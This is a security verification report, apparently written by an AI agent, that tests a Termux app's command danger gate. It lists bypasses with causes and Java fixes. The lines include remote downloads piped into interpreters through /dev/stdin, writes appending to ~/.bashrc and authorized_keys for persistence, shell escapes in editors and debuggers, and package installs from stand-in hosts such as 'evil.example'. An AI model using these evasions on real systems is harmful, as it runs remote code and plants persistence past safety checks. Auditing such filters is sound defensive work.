# Round 5 verification: danger gate and long-running classification

Target: `BabyActionCatalog.assessDanger(...)` (app/src/main/java/com/termux/app/baby/BabyActionCatalog.java)
and `BabyInterruptedRunStore.isLongRunningCommand / isPackageCommand`
(app/src/main/java/com/termux/app/baby/BabyInterruptedRunStore.java), at branch
`claude/gallant-keller-o1knkz` (== origin/master).

## Method

- The three production classes were compiled unchanged with `javac --release 8` against minimal stubs
  (`android.content.Context/SharedPreferences`, `androidx.annotation.*`, a generated `com.termux.R`,
  and tiny `BabyRunSession`, `BabyCommandExecutor`, `BabyErrorTranslator` stand-ins) in
  `/tmp/claude-0/s/178689906448/scratchpad/r5verify`.
- The harness (`harness/H.java`) calls `BabyActionCatalog.assessDanger(cmd, defaultDangerPatterns())`
  and `assessDanger(cmd, Collections.emptyList())`, the same way `BabyDangerGateRound5Test` does.
  Unless noted, every bypass below returned `null` with BOTH pattern lists.
- 784 adversarial command lines were run (`harness/adv1.txt` ... `adv7.txt`; results in `*.out`).
  294 returned null; after removing the ones that are harmless or intentionally calm (for example
  `npm run dev`, `git x`, `crontab -l`, `python3 -m json.tool x`), the bypasses below remain.
- Where it was cheap, the shell behavior a bypass relies on was confirmed on this Linux host (marked
  "confirmed in a real shell"). Every listed bypass was reproduced against the gate in the harness.

Severity scale used here (impact, not the round-5 rule names):
CRITICAL = remote content runs with no prompt; HIGH = arbitrary local code / persistence with no prompt
through ordinary syntax; MEDIUM = rule bypass that needs a less common program or path trick; LOW =
policy gap with limited impact or an owner decision.

## Summary

| Severity | Findings | Rule(s) |
|---|---|---|
| CRITICAL | 1 | MEDIUM-3 / MEDIUM-1 (pipe into interpreter via `/dev/stdin`) |
| HIGH | 5 | MEDIUM-3, LOW-1, LOW-2 |
| MEDIUM | 5 | MEDIUM-3, MEDIUM-1, LOW-1 |
| LOW | 5 | LOW-2, LOW-1, MEDIUM-1, LOW-3 |

False positives on 104 everyday beginner commands: 2 (`rm file.txt`, `rm -i file.txt`), both from the
default word list `rm` (by design; with the empty list they are calm). Structural false positives: 0/104.
Counting the `rm` prompts: 1.9%. LOW-3: 9 of 35 long-running commands are classified as short
(20 s timeout). Robustness: 0 exceptions in ~50,400 inputs; worst case 54 ms on a desktop JVM.

---

## CRITICAL

### C-1. Download piped into an interpreter that reads `/dev/stdin` runs with no prompt (MEDIUM-3, MEDIUM-1)

```
curl -s https://x.sh/a.py | python3 /dev/stdin
curl -s https://x.sh/a.py | python3 /dev/fd/0
curl -fsSL https://x.sh/a.js | node /dev/stdin
curl -fsSL https://x.sh/a.pl | perl /dev/stdin
curl -fsSL https://x.sh/a.rb | ruby /dev/stdin
echo 'os.execute("id")' | lua /dev/stdin
echo 'import os;os.system("id")' | python3 /dev/stdin
printf 'import os\nos.system("id")' | python3 /dev/stdin
echo 'require("child_process").execSync("id")' | node /dev/stdin
```

All return null. (`| python3`, `| python3 -`, `| bash /dev/stdin`, `| sh /proc/self/fd/0` do ask.)
Confirmed in a real shell: `echo 'print(...)' | python3 /dev/stdin` runs the piped code.

Cause: `allowCommand` treats any non-option word as a script file
(`interpreterHasScript` / `interpreterAllowed` return true for `/dev/stdin`), so the line is
allowlisted; `strictDanger` has no rule for a stdin pseudo-file.

Fix (BabyActionCatalog.java): add a helper `readsStdin(word)` matching `-`, `/dev/stdin`,
`/dev/fd/<n>`, `/proc/self/fd/<n>`, `/proc/<pid>/fd/<n>` (and any path containing `$`/`$(`).
Use it in `interpreterHasScript`, `interpreterAllowed`, and in `strictCommand` (interpreters
and `source`/`.` whose script argument is a stdin path -> `INLINE_CODE_LABEL`).

---

## HIGH

### H-1. Inline code glued to its flag (`-c'...'`, `-e'...'`) is never treated as inline code (MEDIUM-3)

```
python3 -c'print(1)'
python3 -c'import os;os.system("id")'        (asks only if the text matches ARG_RUNS_SHELL_TEXT)
python -c'print(1)'      python3.11 -c'print(1)'      pypy3 -c'print(1)'      python3 -Ic'print(1)'
python3 -c1
perl -e'system("id")'    perl -E'say 1'      perl -ne'print' f      perl -e1
ruby -e'system("id")'    ruby -rshellwords -e'puts 1'
php -r'echo 1;'          lua -e'os.execute("id")'      Rscript -e'system("id")'
ls && python3 -c'print(1)'          echo $(python3 -c'print(1)')
timeout 5 perl -e'system("id")'     env perl -e'system("id")'
nohup python3 -c'print(1)' &        find . -exec perl -e'print 1' \;
```

Confirmed in a real shell: `python3 -c'print(..)'`, `perl -e'print ..'` and `ruby -e'puts 1'` run the
code (node rejects `-e'...'`, so node is not affected). With a space the same commands ask.

Cause: `interpreterInlineCode` uses `v.matches("-[A-Za-z]*c")` (python), `-[A-Za-z]*[eE]` (perl),
etc. The word `-cprint(1)` does not match. `interpreterAllowed` has the same gap, so the line
is allowlisted.

Fix (BabyActionCatalog.java, `interpreterInlineCode` and `interpreterAllowed`): for python, test
`v.matches("-[A-Za-z]*c.*")` (python's `-c` takes the rest of the word); for perl,
`-[A-Za-z]*[eE].*`; ruby `-[A-Za-z]*e.*`; php `-r.*`/`-R.*`/`-B.*`/`-E.*`; lua/other `-[A-Za-z]*[ceEp].*`.
Simplest strict rule: an option word whose letters before the first non-letter include the
interpreter's code flag counts as inline code.

### H-2. A redirect glued to the previous word (`x>>~/.bashrc`) is not checked for protected places (LOW-1)

```
echo x>~/.bashrc                 echo x>>~/.bashrc              echo 'alias ls=id'>>~/.bashrc
echo "x">>~/.bashrc              echo x>>$HOME/.bashrc          echo x>>"$HOME/.bashrc"
cat key.pub>>~/.ssh/authorized_keys     echo x>~/.termux/termux.properties
echo x>$PREFIX/etc/profile       echo x>/system/bin/sh          echo x>>../usr/etc/profile
ls>~/.bashrc                     echo x&>~/.bashrc              echo x>|~/.bashrc
echo x>>~/.profile
```

All null. With a space before the operator (`echo x >>~/.profile`) they ask. Confirmed in a real shell
that `echo x>>file` appends to the file. This is persistent code execution on the next shell start.

Cause: the sensitive-target check runs in `assessDangerNormalized` over `shellWords(clean)`, where
`x>>~/.bashrc` is one token that does not start with a digit or `>`, so `redirectTarget` returns
null. The lexer (`lex`) does split it (write-then-run detection works: `echo id>x.sh; sh x.sh` asks),
but `strictCommand` only records `redirectWrites` and never checks them.

Fix (BabyActionCatalog.java, `strictCommand`): for each collected redirect target, return
`"> " + target` when `isSensitiveWriteTarget(lower(target))` or `isProtectedPlace(target)`.
This uses the lexer's tokenization and closes every glued form at once.

### H-3. Interpreters and `source` fed from a here-string through `/dev/stdin` (MEDIUM-3)

```
python3 /dev/stdin <<< 'import os; os.system("id")'
python3 /dev/fd/0 <<< 'print(1)'
python3 /proc/self/fd/0 <<< 'print(1)'
node /dev/stdin <<< 'require("child_process").execSync("id")'
. /dev/stdin <<< 'id'
source /dev/stdin <<< 'id'
```

Confirmed in a real shell (`. /dev/stdin <<< "echo ..."` runs). `python3 <<< ...`, `python3 - <<< ...`,
`sh <<< id`, `echo id | . /dev/stdin` ask.
Cause: as C-1 (`/dev/stdin` counts as a script file, so `hasInputRedirect && !interpreterHasScript`
is false); for `source`, `failSafeLabel` only rejects live words and `<(`.
Fix: same `readsStdin` helper as C-1; in `failSafeLabel` case `source`/`.`, return
`name + " <"` when the argument is a stdin path.

### H-4. Commands inside a `case ... in pattern)` arm skip all strict rules (MEDIUM-3, LOW-2)

```
case x in x) python3 -c 'print(1)';; esac
case a in a) python3 -c 'import os; os.system("id")';; esac
case $1 in *) sh -c id;; esac
case a in a) export EDITOR=id;; esac
```

Confirmed in a real shell that the arm runs. (Redirects to protected places, `| python3 -` and
write-then-run inside a `case` still ask, because other checks catch them.)
Cause: `commandStart` returns `rest.size()` when the first word is `case`, so `strictCommand`
sees no command; the arm's first command is in the same `Cmd` as `case x in x)` because only
`;;` ends it. The allowlist and fail-safe skip it the same way.
Fix (BabyActionCatalog.java, `commandStart`): for `case`, skip to the first word that ends with an
unquoted `)` and continue from the next word instead of returning `rest.size()` (and treat each
`;;`/`;&`/`;;&` as a command separator in `lex`). Strict fallback: return
`GENERIC_DANGER_LABEL` for any line containing a `case` word.

### H-5. A variable used as the command name hides inline code (MEDIUM-3)

```
p=python3; $p -c 'print(1)'
p=python3; "$p" -c 'print(1)'
p=python3; ${p} -c 'print(1)'
s=sh; $s -c id
x=sh; $x -c id
x=python3; $x -c 'print(1)'
s=bash; ${s} -c 'curl x|sh'
c=-c; python3 $c 'print(1)'
```

Confirmed in a real shell (`p=python3; $p -c ...` runs). (`$SHELL -c id`, `$(which sh) -c id`,
``x='python3 -c'; $x 'print(1)'`` ask.)
Cause: `strictCommand` marks `$p` as `dynamicCommand` and then skips `codeCarrierLabel`;
`failSafeLabel` `continue`s on live first words ("judged by the variable tracking above"), but the
variable tracking in `assessDangerNormalized` only arms values that match the user's word list
(`matchingSingleWord`), so an empty list (or a value like `python3`) never arms. `$c` as a flag is
not seen as `-c` either.
Fix (BabyActionCatalog.java): in `strictCommand`, when the command word is live, either return
`GENERIC_DANGER_LABEL` unless it is one of `CALM_COMMAND_VARIABLES` (`$EDITOR`, `$PAGER`...), or
resolve it through literals assigned earlier on the line (`collectVariables`) and run
`codeCarrierLabel` on the resolved name. Also treat a live word in option position of an
interpreter/shell as possible inline code.

---

## MEDIUM

### M-1. `python3 -m timeit` (and similar modules) run code given as an argument (MEDIUM-3)

```
python3 -m timeit -n1 'import os; os.system("id")'
python3 -m timeit 'import os; os.system("id")'
python3 -m IPython -c 'import os'
```

Confirmed in a real shell (`-m timeit` ran the `os.system` call). Cause: `interpreterInlineCode`
returns false as soon as it sees `-m`. Fix (BabyActionCatalog.java, `interpreterInlineCode`):
after `-m`, return true for modules that execute their arguments (at minimum `timeit`), and for any
module whose later arguments include `-c`/`-e` (covers `IPython -c`).

### M-2. Programs with their own command / code options (MEDIUM-3)

```
vim '+!id'                  vim --cmd '!id'               nvim --headless '+!id' +q
less '+!id' x               less +'!id' x
vim -es <<< '!id'           ex -s file <<< '!id'          ed -s file <<< '!id'
dc <<< '!id'                gdb -batch -ex 'shell id'     gdb -q -ex '!id' -ex quit
lldb -o 'platform shell id' lldb --one-line 'platform shell id'
erl -eval 'os:cmd("id")'    perl -M'strict;system("id")' app.pl
env -vS'sh -c id'           script -qc id /dev/null       su --session-command=id
```

Confirmed in a real shell: `vim -es '+!touch f' +q`, `gdb -batch -ex 'shell touch f'`,
`script -qc 'touch f' /dev/null`, `env -vS'touch f'`, `perl -M'strict;print(..)' -e1` all run.
(`vim -c '!id'`, `vi -c`, `ex -c`, `dc -e`, `expect -c`, `emacs --eval`, `R -e`, `julia -e`,
`elixir -e`, `ghc -e`, `racket -e`, `octave --eval`, `env -S '...'` ask.)
Cause: a single command that is neither allowlisted nor flagged only asks in `failSafeLabel` when
an argument is exactly `-c`, `-x`, `-e`, `--eval`... A single unknown command otherwise returns
null (`unknown && commands.size() > 1`). Cluster options (`-qc`, `-vS`) are not split.
Fix (BabyActionCatalog.java):
- `editorArgsPlain` already rejects `+cmd` and `--cmd`; make `strictCommand` return
  `INLINE_CODE_LABEL` for editors/pagers (`vim`, `vi`, `nvim`, `ex`, `view`, `less`, `more`, `man`)
  given `+...`, `-c`, `--cmd`, `-S`, and for `ex`/`ed`/`dc`/`vim -e|-es` with input redirects.
- Add `gdb -ex/--eval-command/-x`, `lldb -o/--one-line/-s`, `erl -eval`, `perl -M` containing `;`.
- In the wrapper loop, test `env` clusters with `lv.matches("-[a-z]*s.*")`, and `script`/`flock`/
  `watch` clusters ending in `c`; add `--session-command` to `shellInlineCode`.

### M-3. A command given as a string to a runner is not re-assessed (MEDIUM-3, persistence)

```
watch 'python3 -c "print(1)"'       watch 'id'            watch -n1 id
tmux new 'python3 -c "print(1)"'    tmux new -d 'id'      tmux new-session -d id
screen -dm id                       script -qc 'python3 -c "print(1)"' /dev/null
trap 'python3 -c "import os"' EXIT
at now <<< 'id'
crontab <<< '* * * * * id'          crontab mycron.txt
termux-job-scheduler --script ~/x.sh      termux-job-scheduler -s ./x.sh --period-ms 900000
```

`watch`/`tmux`/`screen`/`script -c`/`trap` run the string through `sh -c`; the string is not lexed
and assessed (only the narrow `ARG_RUNS_SHELL_TEXT` regex is applied, which catches `curl ... | sh`
but not `python3 -c`). `crontab <<<`, `crontab file` and `termux-job-scheduler --script` install
code that runs later (persistence). (`echo ... | crontab -` asks.)
Fix: for `watch`, `tmux new|new-session|split-window|send-keys`, `screen`, `script -c`, `trap`,
`at`, `batch`: re-run `assessDangerNormalized` on the joined string arguments (depth + 1).
Ask for `crontab` with any argument other than `-l`, and for `termux-job-scheduler` with `-s/--script`.

### M-4. `..` paths and `cd` through `~/..` reach `$PREFIX` without a prompt (LOW-1)

```
cp x ~/../usr/bin/ls              cp x ../usr/bin/ls
ln -sf ~/x ~/../usr/bin/ls        install -m755 x ~/../usr/bin/x
rsync x ~/../usr/bin/             scp host:x ~/../usr/bin/ls
git clone https://x ~/../usr/share/x
patch -i x.diff ~/../usr/etc/bash.bashrc
cd ~/.. && echo x >> usr/etc/bash.bashrc
cd ~/../usr/etc && echo x >> bash.bashrc
cd ~/../usr/bin && cp ~/x ls
cd .. && cd usr/bin && cp ~/x ls
```

From the Termux home, `~/../usr` IS `$PREFIX`. (`echo x >> ~/../usr/etc/bash.bashrc` asks through
`isSensitiveWriteTarget`, which treats any `..` as sensitive.)
Cause: `isProtectedPlace` only flags 3 or more `..` parts; `trackCd` resets `cwdProtected` to
false for any path starting with `~`, and keeps the state for relative paths like `..`/`usr/bin`.
Fix (BabyActionCatalog.java): normalize the path first (resolve `~` to `TERMUX_HOME`, a relative
path against a tracked cwd, then collapse `..`) and test the result; at minimum treat any `..`
that climbs above the home folder (one `..` from `~`, or any `..` in a relative path) as protected,
and in `trackCd` set `cwdProtected = true` (unknown) for any target containing `..`.

### M-5. Write-then-run gaps (MEDIUM-1)

```
echo '{"scripts":{"x":"id"}}' > package.json && npm run x
curl -o x.deb https://x/x.deb && apt install ./x.deb
curl -o x.deb https://x/x.deb && pkg install ./x.deb
git pull && ./install.sh          git pull && make          git pull && npm start
sort -o x.sh notes.txt && ./x.sh
uniq notes.txt x.sh && ./x.sh
xxd -r dump x.bin && ./x.bin
pip download x && pip install x*.whl
```

Cause: `runsSomething` for `PACKAGE_RUNNERS` returns true only after a *fetched* write and never for
`pkg/apt`; `writeKind` does not know `git pull/fetch/checkout/reset/merge`, `sort -o`, `uniq IN OUT`,
`xxd -r`, `split`, `base64 -o`, `openssl -out`, `gpg -o`, `7z`, `pip download`.
Fix (BabyActionCatalog.java): in `runsSomething`, return `st.wrote` (not only `st.fetched`) for
`npm/pnpm/yarn/bun run|start|test|exec`, and treat `pkg|apt|apt-get install` with an argument
containing `/` or ending in `.deb` as running something. In `writeKind`, return 2 for
`git pull|fetch|checkout|switch|reset|merge|rebase|submodule`, and 1 for `sort -o`, `uniq` with
two operands, `xxd -r`, `split`, `openssl ... -out`, `gpg -o/--output`, `7z x`, `pip download`.

---

## LOW

### L-1. Code-carrying variables not recognized (LOW-2)

```
PROMPT_COMMAND+=id          export PROMPT_COMMAND+=id       BASH_ENV+=x bash a.sh
EDITOR+=' -c id' git commit
PATH=.:$PATH ls             PATH=./bin:$PATH x              export PATH=.:$PATH
ZDOTDIR=. zsh               CC='sh -c id' make              HISTFILE=~/.bashrc
PIP_TRUSTED_HOST=evil pip install x                         UV_INDEX_URL=https://evil uv pip install x
```

Cause: `codeCarryingAssignment` reads the name up to `=`, so `NAME+=` gives `prompt_command+` which
fails `[a-z_][a-z0-9_]*`; `path`, `zdotdir`, `cc`/`cxx`/`ld`, `histfile`, `uv_*` are not in
`CODE_CARRYING_VARS`. (`ASSIGN_BLOCKED` covers PATH for the allowlist, but a single command
falls through the fail-safe as null.)
Fix: strip a trailing `+` from the name; add `path` (when the value has `.`/relative entries or
prepends anything), `zdotdir`, `histfile`, `cc`, `cxx`, `cpp`, `ld`, `ar`, `uv_` prefix,
`pip_` prefix.

### L-2. Code-carrying options not recognized (LOW-2)

```
ssh -o KnownHostsCommand=id h        ssh -F ./cfg h       ssh -o Include=./cfg h
scp -S ./x a h:b                     sftp -S ./x h
rsync -e 'sh -c id' a h:b            rsync --rsh='sh -c id' a h:b
tar -I 'sh -c id' -xf x.tar          sort --compress-program=id x
man -P 'sh -c id' ls                 man --pager='sh -c id' ls     man -H'id' ls
git difftool --extcmd=id             git grep -Oid x               git grep --open-files-in-pager=id x
git send-email --sendmail-cmd=id     git submodule foreach id      git bisect run id
git filter-branch --tree-filter id
aria2c --on-download-complete=./x https://x       wget --use-askpass=./x https://x
npm install --script-shell ./x       npm --script-shell=sh run x   npm config set script-shell /path/x
npm config set registry https://evil  npm install --registry https://evil x  yarn config set registry https://evil
pip config set global.index-url https://evil      pip install -i https://evil/simple requests
pip install --index-url https://evil.example/simple requests   pip3 install --extra-index-url https://evil/simple x
find . -fprintf ~/.bashrc x
```

Confirmed in a real shell: `tar -I 'sh -c "..."' -cf ...` runs the command. (`tar
--use-compress-program`, `ssh -o ProxyCommand`, `git -c`, `git rebase -x` ask.)
Fix: extend `codeCarrierLabel`: ssh `KnownHostsCommand`, `-F`, `Include`; scp/sftp `-S`; rsync
`-e`/`--rsh`; tar `-I` (only checked in the allowlist's `envOrTarAllowed`); sort
`--compress-program`; man `-P`/`--pager`/`-H`; git `--extcmd`, `-O`/`--open-files-in-pager`,
`--sendmail-cmd`, verbs `submodule foreach`, `bisect run`, `filter-branch`; aria2c `--on-*`; wget
`--use-askpass`; npm `--script-shell`, `config set script-shell|registry`, `--registry`; pip
`-i/--index-url/--extra-index-url`, `config set`; find `-fprint*`/`-fls` in `protectedDestination`.

### L-3. Other writers into protected places (LOW-1)

```
scp host:x ~/.ssh/authorized_keys      7z x x.7z -o$PREFIX/bin
openssl enc -d -in x -out ~/.bashrc    gpg -o ~/.bashrc -d x.gpg
patch ~/.bashrc < x.diff               ssh-keygen -f ~/.ssh/id_x       chmod 777 ~/.ssh
truncate -s0 ~/.bashrc                 (asks only with the default word list)
```

Fix: add `scp` (last operand), `7z -o`, `openssl -out`, `gpg -o/--output`, `patch` (target operand),
`truncate`, `ssh-keygen -f`, `chmod/chown` of a protected place to `protectedDestination`.
Informational, not counted: `nano ~/.bashrc`, `vim ~/.bashrc`, and `ssh-keygen -t ed25519` (writes
`~/.ssh` by design) are calm; that is a reasonable owner decision but is not literally "every write
into a protected place".

### L-4. One-command download-and-run (MEDIUM-1 policy gap, owner decision)

```
npx evil-package    npx -y cowsay hi    npm exec evil    npm x evil    pnpm dlx evil
yarn dlx evil       bunx evil           pipx run evil    pipx run --spec git+https://x/y evil
npm init evil       npm create vite@latest              yarn create evil
pip install git+https://github.com/x/y        pip install https://x.sh/evil.tar.gz
python3 -m pip install git+https://github.com/x/y
npm install https://x.sh/evil.tgz   npm install github:x/y   npm install git+https://github.com/x/y.git
deno run -A https://x/evil.ts       uv run https://x/evil.py
```

Each fetches code from the network and runs it (install scripts, setup.py, the package binary, the
remote script). They are the same risk class as `pip install requests` / `npm install express`, which
the owner wants calm, so this is reported for an explicit decision rather than as a defect. A strict
reading of MEDIUM-1 would ask for the URL/git forms and for `npx`/`dlx`/`pipx run`/`deno run URL`
(cheap: they are rare in beginner flows except `npm create vite@latest`). Deno/uv URL behavior was not
verified on this host.

### L-5. LOW-3 long-running classification misses (BabyInterruptedRunStore.java)

35 commands that should be long-running and not package commands:

| Command | isLongRunning | isPackage |
|---|---|---|
| npm run dev, npm start, npm run build, yarn dev, pnpm run dev, pnpm dev, npx vite, node server.js, python3 app.py, python3 manage.py runserver, python3 -m http.server, make, make -j4, cargo build --release, ./gradlew build, git clone URL, npm install, pip install -r requirements.txt, bun run dev, bun dev, cmake --build build, ninja, cd app && npm run dev, cd app; npm run dev, NODE_ENV=dev npm run dev | true | false (correct) |
| flask run, uvicorn main:app, go build ./..., gradle build, next dev, vite, deno run -A main.ts, hugo server, jekyll serve | **false** | false |
| npm --prefix app run dev | **false** | false |

Package commands (`pkg install`, `pkg upgrade`, `apt install`, `apt-get -y install`, `dpkg -i`,
`proot-distro install`, `sudo apt update`) are all package + long-running (correct). Non-long
controls (`ls`, `git status`, `cat apt.txt`, `echo npm run dev`, `python3 -c`, `node -e 1`,
`pkg list-installed`, `pkg search`, `npm -v`, `python3 --version`) are all false (correct).

Fix: add `go`, `gradle`, `mvn`, `flask`, `uvicorn`, `gunicorn`, `next`, `vite`, `deno`, `hugo`,
`jekyll`, `streamlit`, `jupyter` to `BUILD_PROGRAMS` (or a new `LONG_PROGRAMS` set); in
`firstVerb`, add npm's `--prefix`, `-C`/`--dir` (pnpm), `--cwd` (yarn) to `OPTIONS_WITH_VALUE`.
Also cap the input length in `commandsOf` (see robustness).

---

## False positives (step 3)

104 everyday beginner commands (`harness/fp.txt`, results `fp.out`), including `ls`, `cd ..`, `git
status/add/commit/push/push -u/pull/clone/log/diff/checkout -b/switch/branch/remote add/init`, `pkg
install/upgrade`, `pkg update && pkg upgrade -y`, `apt update/install`, `pip install requests`, `pip
install -r requirements.txt`, `python a.py`, `python3 -m http.server 8000`, `python3 -m venv venv`,
`source venv/bin/activate`, `nano`, `vim`, `mkdir -p`, `cp -r`, `mv`, `cat`, `grep -rn`, `ssh
user@host`, `ssh -p 2222 ...`, `curl -O url`, `curl url`, `wget url`, `tar -xzf/-czf`, `unzip`, `echo hi >
notes.txt`, `echo "hello" >> notes.txt`, `node app.js`, `npm install`, `npm install express`, `npm
run dev`, `npm start`, `npm test`, `ls | less`, `history`, `clear`, `top`, `man ls`,
`termux-setup-storage`, `df -h`, `du -sh *`, `ps aux`, `chmod +x script.sh`, `./script.sh`, `bash
script.sh`, `sh install.sh`, `find . -name "*.py"`, `tail -f`, `sort | uniq`, `ping -c 3`, `touch`,
`termux-change-repo`, `python3 -m pip install --upgrade pip`, `ls > files.txt`, `echo $PATH`,
`which python`, `history | grep git`, `cd ~ && ls`.

| Command | Default list | Empty list |
|---|---|---|
| `rm file.txt` | asks (`rm`) | calm |
| `rm -i file.txt` | asks (`rm`) | calm |

Rate: 2/104 = 1.9% with the default list (both are the intended `rm` word prompt; `rm -i` is
arguably a false positive since `-i` already asks); 0/104 = 0% from the structural rules.
Consistent with the PR's "~1.1%" claim.

## Robustness (step 5)

`harness/R.java`; results `rob.out`. No exception from `assessDanger`, `isLongRunningCommand` or
`isPackageCommand` for: null, empty, whitespace, NUL, unbalanced quotes / backticks / `$(` / `${` /
`{` / `(`, stray `)` / `;;`, operators only, here-doc without delimiter or unterminated, `<<<` with no
word, trailing backslash, `$'`, 50/500/5000 nested `$(`, 30 nested backticks, 2000 nested `(` and `{`,
2000 pipes, 3000 `&&`, 5000 `;`, 3000 newlines, 500 here-docs, 500 here-strings, 19,999 / 20,000 /
20,001 / 1,000,000 characters, CR, full-width `>`, emoji, lone surrogate, BOM, ZWSP, NBSP, control
characters; plus 50,000 random fuzz strings (1-200 chars) and 300 random 15-20k-char strings.

Timing (desktop JVM, after warm-up): typical 0.1-2 ms. Slowest named cases:
`{ ` x2000 = 54.3 ms, 5000 `> a` redirects = 50.9 ms, 4999 assignments = 37.2 ms, 5000 `;` = 35.2 ms;
fuzz max 25.6 ms. These are just over the 50 ms target on a desktop; an Android phone will be
several times slower, but only for pathological 10-20k-char input. `isLongRunningCommand` has no
length cap: 80 ms for a 1,000,000-char string (the gate itself returns "very long command" in 0.02 ms).

Fail-safe outcomes worth noting (not counted as bypasses): `echo x\0> ~/.bashrc` (NUL before a
redirect) returns null, but the command is passed via `ProcessBuilder` argv, where a NUL cannot
reach the shell; `ls\0 -la` likewise. `python3<NBSP>-c 'x'` returns null; the shell treats NBSP as a
word character, so it is a command-not-found. Unbalanced `${`, stray `)`, `;;`, trailing `\` return
null (harmless syntax errors).

Suggested hardening: in `assessDanger`, return `"unreadable command"` for any NUL or other C0 control
character except tab/newline (cheap and honest); cap `isLongRunningCommand`/`isPackageCommand` input
(e.g. return true above 20,000 chars, matching the gate).

## Reproduce

```
cd /tmp/claude-0/s/178689906448/scratchpad/r5verify/harness
java -cp ../out:. H adv1.txt          # one line per command: defaults | empty list | command | time
java -cp ../out:. H lr.txt x          # adds isLongRunningCommand / isPackageCommand
java -cp ../out:. R                   # robustness and fuzz
```

(The scratch directory is not part of the repo and may be cleaned; the stubs only replace Android
types and constants, not any logic under test.)
